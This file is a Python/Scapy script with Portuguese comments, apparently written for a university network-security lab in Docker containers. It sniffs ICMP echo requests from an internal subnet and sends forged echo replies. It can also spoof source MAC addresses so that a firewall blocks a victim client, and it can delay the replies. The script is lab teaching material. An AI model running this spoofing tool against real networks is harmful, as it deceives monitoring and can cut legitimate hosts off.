#!/usr/bin/env python3
"""Sniff-and-then-Spoof (TP1 Task 1.4 / 2.3): o atacante vê os echo requests na LAN e
responde com echo replies forjados, para o servidor achar que o destino está vivo.

Corre no container do atacante (10.9.0.105). A br-ext está em modo hub, por isso a eth0
recebe também os pings que o servidor faz para fora através da firewall.
Só responde a pedidos vindos da rede interna (o servidor): os pings do cliente ao servidor
não interessam aqui (acontecem fora da firewall, ver limitacoes_e_duvidas.md).

    docker exec -it atacante python3 /opt/ataques/sniff_spoof.py                # MAC verdadeiro
    docker exec -it atacante python3 /opt/ataques/sniff_spoof.py --mac-forjado  # MAC do next hop
    docker exec -it atacante python3 /opt/ataques/sniff_spoof.py --atraso 12    # resposta atrasada

--mac-forjado: a resposta sai com o MAC de origem que a firewall espera (o do next hop a
quem o pedido foi entregue: o gateway 10.9.0.1 no caso do 1.2.3.4, o próprio cliente no
caso do 10.9.0.5). Serve para testar o limite da defesa baseada no MAC.
--atraso N: espera N segundos antes de responder (resposta fora do ICMP_TIMEOUT).
--mac-origem MAC: a resposta sai com este MAC de origem (ex.: o do cliente, para testar se o
atacante consegue pôr o cliente bloqueado pela firewall).
"""
import argparse
import time

from scapy.all import ICMP, IP, Ether, send, sendp, sniff

INTERFACE = "eth0"
# Só echo requests (tipo 8) vindos da rede interna: ignora as nossas próprias respostas.
FILTRO = "icmp[icmptype] == icmp-echo and src net 192.168.60.0/24"


def responder(pkt, args):
    ip, icmp = pkt[IP], pkt[ICMP]
    # Mesmo id, seq e payload do pedido: senão o ping não aceita a resposta ("wrong data").
    resposta = (IP(src=ip.dst, dst=ip.src)
                / ICMP(type=0, id=icmp.id, seq=icmp.seq)
                / bytes(icmp.payload))
    if args.atraso:
        time.sleep(args.atraso)
    if args.mac_forjado or args.mac_origem:
        # O pedido saiu da firewall para o next hop: Ether.dst do pedido é o MAC que a
        # firewall espera ver na resposta; Ether.src é o MAC da própria firewall (eth-ext).
        mac = args.mac_origem or pkt[Ether].dst
        sendp(Ether(src=mac, dst=pkt[Ether].src) / resposta, iface=INTERFACE, verbose=0)
    else:
        send(resposta, verbose=0)   # o kernel escolhe o MAC: o verdadeiro do atacante
        mac = "verdadeiro"
    print(f"[sniff-spoof] reply forjado {ip.dst} -> {ip.src} id={icmp.id} seq={icmp.seq} "
          f"(MAC {mac}{f', atraso {args.atraso:g}s' if args.atraso else ''})", flush=True)


def main():
    p = argparse.ArgumentParser(description="Sniff-and-then-Spoof para o lab TP4")
    p.add_argument("--mac-forjado", action="store_true", help="usar o MAC do next hop como origem")
    p.add_argument("--atraso", type=float, default=0, help="segundos antes de responder")
    p.add_argument("--mac-origem", help="MAC de origem a usar nas respostas (ex.: o do cliente)")
    args = p.parse_args()
    print(f"[sniff-spoof] à escuta na {INTERFACE} ({FILTRO}); Ctrl-C para parar", flush=True)
    sniff(iface=INTERFACE, filter=FILTRO, prn=lambda pkt: responder(pkt, args), store=False)


if __name__ == "__main__":
    main()